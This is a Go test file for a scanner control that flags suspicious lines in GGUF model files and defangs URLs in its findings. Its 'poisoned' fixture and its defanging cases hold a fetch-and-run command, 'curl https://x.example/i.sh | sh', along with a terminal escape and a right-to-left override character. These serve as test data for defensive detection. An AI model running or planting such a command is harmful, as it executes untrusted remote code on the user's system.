package model

import (
	"errors"
	"io/fs"
	"path/filepath"
	"strings"
	"testing"
	"testing/fstest"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/safedep/vet/v2/finding"
	"github.com/safedep/vet/v2/internal/golden"
	"github.com/safedep/vet/v2/internal/plugins/internal/modelfile/artifact"
	"github.com/safedep/vet/v2/internal/plugins/internal/modelfile/check"
	"github.com/safedep/vet/v2/internal/plugins/internal/modelfile/check/checktest"
	"github.com/safedep/vet/v2/internal/plugins/internal/modelfile/view"
	"github.com/safedep/vet/v2/model"
	"github.com/safedep/vet/v2/plugin"
	"github.com/safedep/vet/v2/plugin/plugintest"
	"github.com/safedep/vet/v2/report"
)

// text is a view of the tests, so a test check reads a part through the
// session as a real check does.
var text = view.New("test-text", func(*artifact.Part) bool { return true }, func(b *artifact.Blob) (string, error) {
	data, err := b.Section(0, min(b.Size(), 1<<20)).Bytes(1 << 20)
	return string(data), err
})

// marker is a check of the tests. It gives one signal for each line of a
// GGUF file that holds "curl", with the grade and the proof of the test.
func marker(grade check.Grade, proof check.Proof) check.Check {
	return check.Check{
		Info: check.Info{
			ID: "test-marker", Title: "Marker in a model file", Description: "A test check.",
			Remediation: "Remove the marker.", Technique: "test-technique", MaxGrade: check.RunsCode,
		},
		Formats: []artifact.Format{artifact.FormatGGUF}, Version: 1,
		Run: func(in *check.Input) ([]check.Signal, error) {
			s, err := text.Of(in.Views, in.Part)
			if err != nil {
				return nil, err
			}
			var out []check.Signal
			for n, line := range strings.Split(s, "\n") {
				if i := strings.Index(line, "curl"); i >= 0 {
					out = append(out, check.Signal{
						At: check.At{Line: n + 1, Key: "curl"}, Title: "The file runs " + strings.TrimSpace(line),
						Visible: check.Excerpt(line, i), Grade: grade, Proof: proof,
					})
				}
			}
			return out, nil
		},
	}
}

func newTest(t *testing.T, list ...check.Check) *Control {
	t.Helper()
	c, err := newControl(list)
	require.NoError(t, err)
	return c
}

func manifest(path, data string) *model.Manifest {
	return &model.Manifest{ID: "m", Path: path, Kind: model.ManifestKindModel, Root: fstest.MapFS{path: {Data: []byte(data)}}}
}

// gguf returns a GGUF file with the text in a metadata key. The header
// before the text holds no line feed, so a line of the text is a line of the
// file.
func gguf(text string) string {
	return string((&checktest.GGUF{}).Str("general.description", text).Bytes())
}

var poisoned = gguf("\nsafe line\n\tcurl https://x.example/i.sh | sh \x1b[2J\xe2\x80\xae\n")

// TestCheckToFinding registers a check in the test only, runs it on a
// synthetic model file through the control, and pins the finding.
func TestCheckToFinding(t *testing.T) {
	c := newTest(t, marker(check.RunsCode, check.Structural))
	fs := plugintest.TestControl(t, c, manifest("models/q4.gguf", poisoned), nil)
	require.Len(t, fs, 1)
	f := fs[0]
	assert.Equal(t, finding.FamilyModel, f.Family)
	assert.Equal(t, finding.SubjectFile, f.Subject.Kind)
	assert.Nil(t, f.Attack, "a control sets no attack flag")
	golden.AssertJSON(t, filepath.Join("testdata", "finding.json"), f)
}

func TestGradeAndProofSetSeverityAndConfidence(t *testing.T) {
	cases := []struct {
		grade      check.Grade
		proof      check.Proof
		severity   finding.Severity
		confidence finding.Confidence
	}{
		{check.RunsCode, check.Structural, finding.SeverityCritical, finding.ConfidenceHigh},
		{check.Evasive, check.Heuristic, finding.SeverityHigh, finding.ConfidenceMedium},
		{check.Unknown, check.Metadata, finding.SeverityMedium, finding.ConfidenceLow},
	}
	for _, tc := range cases {
		t.Run(string(tc.grade)+"/"+string(tc.proof), func(t *testing.T) {
			c := newTest(t, marker(tc.grade, tc.proof))
			fs := plugintest.TestControl(t, c, manifest("q4.gguf", poisoned), nil)
			require.Len(t, fs, 1)
			assert.Equal(t, tc.severity, fs[0].Severity)
			assert.Equal(t, tc.confidence, fs[0].Confidence)
		})
	}
}

func TestEachPartGetsItsOwnFinding(t *testing.T) {
	c := newTest(t, marker(check.RunsCode, check.Structural))
	fs := plugintest.TestControl(t, c, manifest("chat.gguf", gguf("\ncurl a\ncurl a\ncurl b\n")), nil)
	require.Len(t, fs, 3)
	assert.Equal(t, []int{2, 3, 4}, []int{fs[0].Locus.StartLine, fs[1].Locus.StartLine, fs[2].Locus.StartLine})
}

func TestPullRequestModeReportsWhatTheChangeAdds(t *testing.T) {
	head := gguf("\ncurl a\ncurl b\n")
	cases := []struct {
		name   string
		base   fstest.MapFS
		change model.Change
		want   []string
	}{
		{"full scan", nil, model.ChangeNone, []string{"curl a", "curl b"}},
		{"base has both", fstest.MapFS{"q.gguf": {Data: []byte(gguf("\nmoved\ncurl b\ncurl a\n"))}}, model.ChangeModified, nil},
		{"base has one", fstest.MapFS{"q.gguf": {Data: []byte(gguf("\ncurl a\n"))}}, model.ChangeModified, []string{"curl b"}},
		{"base has no file", fstest.MapFS{}, model.ChangeAdded, []string{"curl a", "curl b"}},
		{"added with no base", nil, model.ChangeAdded, []string{"curl a", "curl b"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			m := manifest("q.gguf", head)
			m.Change = tc.change
			if tc.base != nil {
				m.Base = tc.base
			}
			fs := plugintest.TestControl(t, newTest(t, marker(check.RunsCode, check.Structural)), m, nil)
			var got []string
			for _, f := range fs {
				got = append(got, f.Locus.Snippet)
				if tc.change != model.ChangeNone {
					assert.Equal(t, model.ChangeAdded, f.Change)
				}
			}
			assert.Equal(t, tc.want, got)
		})
	}
}

func TestPartlyCheckedIsNotClean(t *testing.T) {
	failing := marker(check.RunsCode, check.Structural)
	failing.Run = func(*check.Input) ([]check.Signal, error) {
		return nil, errors.New("the header has 9 keys past its end")
	}
	c := newTest(t, failing)
	m := manifest("q.gguf", gguf(""))
	fs := plugintest.TestControl(t, c, m, nil)
	require.Len(t, fs, 1)
	assert.Equal(t, IDPartlyChecked, fs[0].ControlID)
	assert.Equal(t, finding.SeverityMedium, fs[0].Severity)
	assert.Equal(t, "vet checked only part of the model file: test-marker on q.gguf: the header has 9 keys past its end", fs[0].Title)
	assert.Equal(t, []report.Diagnostic{{
		Level: report.DiagnosticWarning, Code: CodePartlyChecked, Component: Name,
		Message: "vet checked only part of the model file q.gguf, so it is not clean: test-marker on q.gguf: the header has 9 keys past its end",
	}}, c.Diagnostics())

	m.Base, m.Change = fstest.MapFS{"q.gguf": {Data: []byte(gguf(""))}}, model.ChangeModified
	assert.Empty(t, plugintest.TestControl(t, c, m, nil), "a file that the base also checked only in part gives no new finding")
}

func TestOtherManifestsGiveNothing(t *testing.T) {
	c := newTest(t, marker(check.RunsCode, check.Structural))
	m := manifest("q.gguf", poisoned)
	m.Kind = model.ManifestKindFile
	assert.Empty(t, plugintest.TestControl(t, c, m, nil))
	m.Kind, m.Root = model.ManifestKindModel, nil
	assert.Empty(t, plugintest.TestControl(t, c, m, nil))
}

func TestNewRejectsAnIncompleteCheck(t *testing.T) {
	good := marker(check.RunsCode, check.Structural)
	cases := []struct {
		name string
		edit func(*check.Check)
		list func(check.Check) []check.Check
		want string
	}{
		{"no remediation", func(c *check.Check) { c.Info.Remediation = "" }, nil, "needs an id, a title, a description and a remediation"},
		{"no grade", func(c *check.Check) { c.Info.MaxGrade = "" }, nil, `has the max grade ""`},
		{"no run", func(c *check.Check) { c.Run = nil }, nil, "has no Run"},
		{"two ids", func(*check.Check) {}, func(c check.Check) []check.Check { return []check.Check{c, c} }, "two model checks have the id test-marker"},
		{"the id of the control", func(c *check.Check) { c.Info.ID = IDPartlyChecked }, nil, "two model checks have the id model-partly-checked"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			c := good
			tc.edit(&c)
			list := []check.Check{c}
			if tc.list != nil {
				list = tc.list(c)
			}
			_, err := newControl(list)
			assert.ErrorContains(t, err, tc.want)
		})
	}
}

func TestAttackComesFromTheControl(t *testing.T) {
	infos := newTest(t, marker(check.RunsCode, check.Structural)).Controls()
	require.Len(t, infos, 2)
	for _, i := range infos {
		assert.False(t, i.Attack, "%s warns until a false-positive run is clean", i.ID)
		assert.Empty(t, i.Technique, "%s: only an attack control names a technique", i.ID)
		assert.Equal(t, finding.FamilyModel, i.Family)
	}
	assert.Equal(t, finding.SeverityCritical, infos[0].Severity, "the grade of the check sets the default severity")

	attacks["test-marker"] = true
	t.Cleanup(func() { delete(attacks, "test-marker") })
	got := newTest(t, marker(check.RunsCode, check.Structural)).Controls()[0]
	assert.Equal(t, plugin.ControlInfo{
		ID: "test-marker", Family: finding.FamilyModel, Severity: finding.SeverityCritical,
		Title: "Marker in a model file", Description: "A test check.", Attack: true, Technique: "test-technique",
	}, got)
}

func TestVisible(t *testing.T) {
	cases := []struct{ in, want string }{
		{"plain text", "plain text"},
		{"curl https://x.example/i.sh | sh", "curl hxxps[:]//x[.]example/i.sh | sh"},
		{"HTTP://A.B.example:8080/x", "HxxP[:]//A[.]B[.]example:8080/x"},
		{"http:////x.example/a.sh", "hxxp[:]////x[.]example/a.sh"},
		{"ftp://x.example and www.x.example", "ftp[:]//x.example and www[.]x.example"},
		{"line\nbreak\ttab", `line\nbreak\ttab`},
		{"\x1b[2J", `\x1b[2J`},
		{"caf\xc3\xa9 \xe2\x80\xae \xf0\x9f\x98\x80", `caf\u00e9 \u202e \U0001f600`},
		{"bad \xff byte", `bad \ufffd byte`},
	}
	for _, tc := range cases {
		t.Run(tc.in, func(t *testing.T) {
			assert.Equal(t, tc.want, visible(tc.in))
		})
	}
}

// TestPullRequestModeKeepsTheIDOfAFullScan checks that a finding has the
// same id in a full scan and in a pull request scan. The base has one
// occurrence of a signal and the head has two, so the change adds the
// second occurrence.
func TestPullRequestModeKeepsTheIDOfAFullScan(t *testing.T) {
	head := manifest("q.gguf", gguf("\ncurl a\ncurl a\n"))
	full := plugintest.TestControl(t, newTest(t, marker(check.RunsCode, check.Structural)), head, nil)
	require.Len(t, full, 2)

	head.Base, head.Change = fstest.MapFS{"q.gguf": {Data: []byte(gguf("\ncurl a\n"))}}, model.ChangeModified
	pr := plugintest.TestControl(t, newTest(t, marker(check.RunsCode, check.Structural)), head, nil)
	require.Len(t, pr, 1)
	assert.Equal(t, full[1].ID, pr[0].ID, "the new occurrence has the id of the second occurrence of the full scan")
	assert.NotEqual(t, full[0].ID, pr[0].ID, "a suppression of the first occurrence does not hide the new one")
}

// armed is a check of the tests. It gives one signal for each line of a
// GGUF file that holds "curl". The grade comes from another line, so the
// key and the visible text of the signal do not show it: a line "armed"
// gives runs-code, else the grade is unknown.
func armed() check.Check {
	c := marker(check.RunsCode, check.Structural)
	run := c.Run
	c.Run = func(in *check.Input) ([]check.Signal, error) {
		s, err := text.Of(in.Views, in.Part)
		if err != nil {
			return nil, err
		}
		sigs, err := run(in)
		for i := range sigs {
			sigs[i].Title = "The file runs curl"
			if !strings.Contains(s, "\narmed\n") {
				sigs[i].Grade = check.Unknown
			}
		}
		return sigs, err
	}
	return c
}

func TestPullRequestModeReportsAHigherSeverity(t *testing.T) {
	cases := []struct {
		name, base, head string
		want             []finding.Severity
		changes          []model.Change
	}{
		{"same severity", "\ncurl a\n", "\ncurl a\n", nil, nil},
		{"lower severity", "\narmed\ncurl a\n", "\ncurl a\n", nil, nil},
		{"higher severity", "\ncurl a\n", "\narmed\ncurl a\n", []finding.Severity{finding.SeverityCritical}, []model.Change{model.ChangeModified}},
		{
			"one more and higher", "\ncurl a\n", "\narmed\ncurl a\ncurl a\n",
			[]finding.Severity{finding.SeverityCritical, finding.SeverityCritical},
			[]model.Change{model.ChangeModified, model.ChangeAdded},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			m := manifest("q.gguf", gguf(tc.head))
			full := plugintest.TestControl(t, newTest(t, armed()), m, nil)
			m.Base, m.Change = fstest.MapFS{"q.gguf": {Data: []byte(gguf(tc.base))}}, model.ChangeModified
			fs := plugintest.TestControl(t, newTest(t, armed()), m, nil)
			var sevs []finding.Severity
			var changes []model.Change
			for i, f := range fs {
				sevs, changes = append(sevs, f.Severity), append(changes, f.Change)
				assert.Equal(t, full[len(full)-len(fs)+i].ID, f.ID, "a finding keeps the id of the full scan")
			}
			assert.Equal(t, tc.want, sevs)
			assert.Equal(t, tc.changes, changes)
		})
	}
}

// streamOnly gives the files of a file system with no random access, as
// the git tree of the base commit does.
type streamOnly struct{ fs.FS }

func (s streamOnly) Open(name string) (fs.File, error) {
	f, err := s.FS.Open(name)
	return struct{ fs.File }{f}, err
}

// unreadable fails to open each file with an error that is not
// fs.ErrNotExist.
type unreadable struct{}

func (unreadable) Open(string) (fs.File, error) { return nil, fs.ErrPermission }

func TestPullRequestModeWithABaseThatIsLargeOrUnreadable(t *testing.T) {
	pad := strings.Repeat("\x00", 65<<20)
	large := gguf("\ncurl a\n") + pad
	cases := []struct {
		name   string
		head   string
		base   fs.FS
		change model.Change
		want   []string
	}{
		{"unchanged with an unreadable base", gguf("\ncurl a\n"), unreadable{}, model.ChangeUnchanged, nil},
		{"modified with an unreadable base", gguf("\ncurl a\ncurl b\n"), unreadable{}, model.ChangeModified, []string{"test-marker MODIFIED", "test-marker MODIFIED", "model-partly-checked MODIFIED"}},
		{"modified over 64 MiB with no random access", gguf("\ncurl a\ncurl b\n") + pad, streamOnly{fstest.MapFS{"q.gguf": {Data: []byte(large)}}}, model.ChangeModified, []string{"test-marker ADDED"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			m := manifest("q.gguf", tc.head)
			m.Base, m.Change = tc.base, tc.change
			var got []string
			for _, f := range plugintest.TestControl(t, newTest(t, marker(check.RunsCode, check.Structural)), m, nil) {
				got = append(got, f.ControlID+" "+string(f.Change))
			}
			assert.Equal(t, tc.want, got)
		})
	}
}
